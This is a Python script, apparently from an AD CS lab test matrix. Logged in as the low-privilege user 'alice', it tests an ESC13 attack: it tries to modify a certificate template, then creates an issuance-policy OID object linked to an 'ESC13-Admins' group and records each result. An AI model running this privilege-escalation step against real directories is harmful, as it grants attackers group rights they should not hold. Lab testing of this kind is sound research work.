#!/usr/bin/env python3
"""r4h3c/oid_add.py - row 54: as alice, create the msPKI-Enterprise-Oid object
under CN=OID and set msDS-OIDToGroupLink to ESC13-Admins.

Arguments: <dc-ip> <base-dn> <oid> <oid-object-cn> <group-dn> <out.txt>
Also attempts, first, to write the User template's msPKI-Certificate-Policy as
alice (expected to fail: alice is only a CN=OID writer).
"""
import sys
import traceback

from ldap3 import Server, Connection, ALL, MODIFY_ADD, MODIFY_REPLACE
from ldap3.core.exceptions import LDAPException

dc, base, oid, cn, group_dn, out = sys.argv[1:7]
alice_pw = "P@ssw0rd-alice"
lines = []


def emit(text):
    lines.append(text)
    print(text)


try:
    server = Server(dc, get_info=ALL)
    conn = Connection(server, user="LAB\\alice", password=alice_pw, authentication="NTLM",
                      auto_bind=True, receive_timeout=20)
    emit("bind=ok as LAB\\alice")

    tpl_dn = "CN=User,CN=Certificate Templates,CN=Public Key Services,CN=Services,CN=Configuration," + base
    conn.modify(tpl_dn, {"msPKI-Certificate-Policy": [(MODIFY_REPLACE, [oid])]})
    if conn.result["result"] == 0:
        emit("template_write=UNEXPECTED SUCCESS result=%s" % conn.result)
    else:
        emit("template_write=denied result=%s %s" % (conn.result["result"], conn.result["description"]))
    emit("template_write_ldap_result=%s" % conn.result)

    oid_dn = "CN=%s,CN=OID,CN=Public Key Services,CN=Services,CN=Configuration,%s" % (cn, base)
    attrs = {
        "objectClass": ["top", "msPKI-Enterprise-Oid"],
        "cn": [cn],
        "msPKI-Cert-Template-OID": [oid],
    }
    conn.add(oid_dn, attributes=attrs)
    emit("oid_add_result=%s %s" % (conn.result["result"], conn.result["description"]))
    if conn.result["result"] == 0:
        conn.modify(oid_dn, {"msDS-OIDToGroupLink": [(MODIFY_ADD, [group_dn])]})
        emit("oid_link_result=%s %s" % (conn.result["result"], conn.result["description"]))
    else:
        emit("oid_link=skipped")

    conn.search(oid_dn, "(objectClass=*)",
                attributes=["cn", "displayName", "msPKI-Cert-Template-OID", "msDS-OIDToGroupLink", "flags", "objectGUID"],
                search_scope="BASE")
    for entry in conn.entries:
        emit("created_dn=%s" % entry.entry_dn)
        for attr in ("cn", "msPKI-Cert-Template-OID", "msDS-OIDToGroupLink", "flags", "objectGUID"):
            if attr in entry:
                emit("  %s=%s" % (attr, entry[attr].value))
    conn.unbind()
except Exception:
    emit("EXCEPTION")
    emit(traceback.format_exc())

open(out, "w").write("\n".join(lines) + "\n")
